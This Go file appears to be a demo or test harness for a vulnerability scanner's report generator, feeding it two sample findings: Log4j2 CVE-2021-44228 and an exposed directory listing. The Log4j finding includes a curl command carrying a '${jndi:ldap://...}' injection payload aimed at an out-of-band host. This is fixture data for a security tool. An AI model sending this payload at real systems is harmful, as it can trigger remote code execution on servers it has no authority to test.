package main

import (
	"fmt"
	"os"

	"vscan/internal/report"
	"vscan/internal/scan"
)

func main() {
	dir := "/tmp/vr-data"
	_ = os.MkdirAll(dir, 0o755)
	in := []scan.Finding{
		{
			Severity: "高危", Title: "Apache Log4j2 远程代码执行（CVE-2021-44228）",
			Category: "cve,rce,log4j", URL: "https://app.example.com:8443/api/login",
			CVE: "CVE-2021-44228", CVSS: 10, State: "确认", TemplateID: "CVE-2021-44228",
			Score: 98.6, EPSS: 0.974, KEV: true,
			Description: "目标使用存在 JNDI 注入的 Log4j2 版本，攻击者可通过构造 ${jndi:ldap://...} 触发远程类加载。",
			Remediation: "Upgrade to Log4j 2.17.1 or later.",
			References:  []string{"https://nvd.nist.gov/vuln/detail/CVE-2021-44228"},
			CurlCommand: "curl -i -sS 'https://app.example.com:8443/api/login' -H 'X-Api-Version: ${jndi:ldap://x.oast.pro/a}'",
			Request:     "GET /api/login HTTP/1.1\r\nHost: app.example.com:8443\r\nUser-Agent: Mozilla/5.0\r\nCookie: JSESSIONID=ABCDEF123456\r\nAccept: */*\r\n\r\n",
			Response:    "HTTP/1.1 200 OK\r\nServer: Apache-Coyote/1.1\r\nContent-Type: text/html\r\nSet-Cookie: JSESSIONID=ABCDEF123456; Path=/\r\n\r\n<html><head><title>Login</title></head><body>ok</body></html>",
		},
		{
			Severity: "中危", Title: "目录浏览开启", Category: "exposure,listing",
			URL: "http://files.example.com:8080/backup/", CVSS: 5.3, State: "确认",
			TemplateID: "dir-listing", Score: 33.2,
			Response: "HTTP/1.1 200 OK\r\n\r\n<title>Index of /backup</title>\n<a href=\"../\">../</a>\n<a href=\"db_20260101.sql\">db_20260101.sql</a>",
			Request:  "GET /backup/ HTTP/1.1\r\nHost: files.example.com:8080\r\n\r\n",
		},
	}
	out, files, err, warns := report.Write(dir, in, report.Formats{HTML: true, PDF: true, DOCX: true, TXT: true, JSON: true}, true, false)
	fmt.Println("outDir:", out)
	fmt.Println("files:", files)
	fmt.Println("err:", err)
	fmt.Println("warnings:", warns)
}
